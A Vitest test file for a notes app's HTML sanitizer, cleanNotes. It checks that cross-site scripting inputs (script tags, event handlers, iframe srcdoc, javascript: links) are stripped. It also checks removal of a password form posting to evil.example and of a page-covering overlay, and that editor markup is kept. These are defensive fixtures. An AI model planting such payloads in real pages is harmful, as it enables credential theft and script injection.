import { describe, expect, it } from 'vitest';

import { cleanNotes } from '@src/lib/noteHtml.ts';

describe('cleanNotes', () => {
  it.each([
    ['a script', '<p>Hi</p><script>steal()</script>'],
    ['an event handler', '<p>Hi</p><img src="x" onerror="steal()">'],
    ['a handler on an allowed tag', '<p onclick="steal()">Hi</p>'],
    ['an svg', '<svg onload="steal()"></svg><p>Hi</p>'],
    ['a frame', '<iframe srcdoc="<script>steal()</script>"></iframe><p>Hi</p>'],
    ['a script link', '<p>Hi <a href="javascript:steal()">there</a></p>'],
  ])('takes out %s', (_, html) => {
    const clean = cleanNotes(html);
    expect(clean).toContain('Hi');
    expect(clean).not.toMatch(/steal|<img|<svg|<iframe|<script/);
  });

  it('takes out a form that asks for a password', () => {
    const clean = cleanNotes('<form action="https://evil.example"><input name="password" type="password"></form>');
    expect(clean).toBe('');
  });

  it('keeps an element from covering the page', () => {
    const clean = cleanNotes('<div style="position: fixed; inset: 0; color: red">Hi</div><style>body{display:none}</style>');
    expect(clean).toBe('<div style="color: red;">Hi</div>');
  });

  it('keeps what the editor writes', () => {
    const html =
      '<h2 style="text-align: center;">Plan</h2>' +
      '<p><span style="color: red;">Red</span> <mark>marked</mark> x<sup>2</sup></p>' +
      '<ul data-type="taskList"><li data-checked="true" data-type="taskItem">' +
      '<label><input type="checkbox" checked="checked"><span></span></label><div><p>Socks</p></div></li></ul>' +
      '<table style="min-width: 50px;"><colgroup><col style="min-width: 25px;"></colgroup>' +
      '<tbody><tr><th colspan="1" rowspan="1"><p>A</p></th></tr></tbody></table>';
    expect(cleanNotes(html)).toBe(html);
  });

  it('keeps links, without telling the site where they came from', () => {
    expect(cleanNotes('<a target="_blank" href="https://example.com">Site</a>')).toBe(
      '<a target="_blank" href="https://example.com" rel="noopener noreferrer nofollow">Site</a>'
    );
  });
});
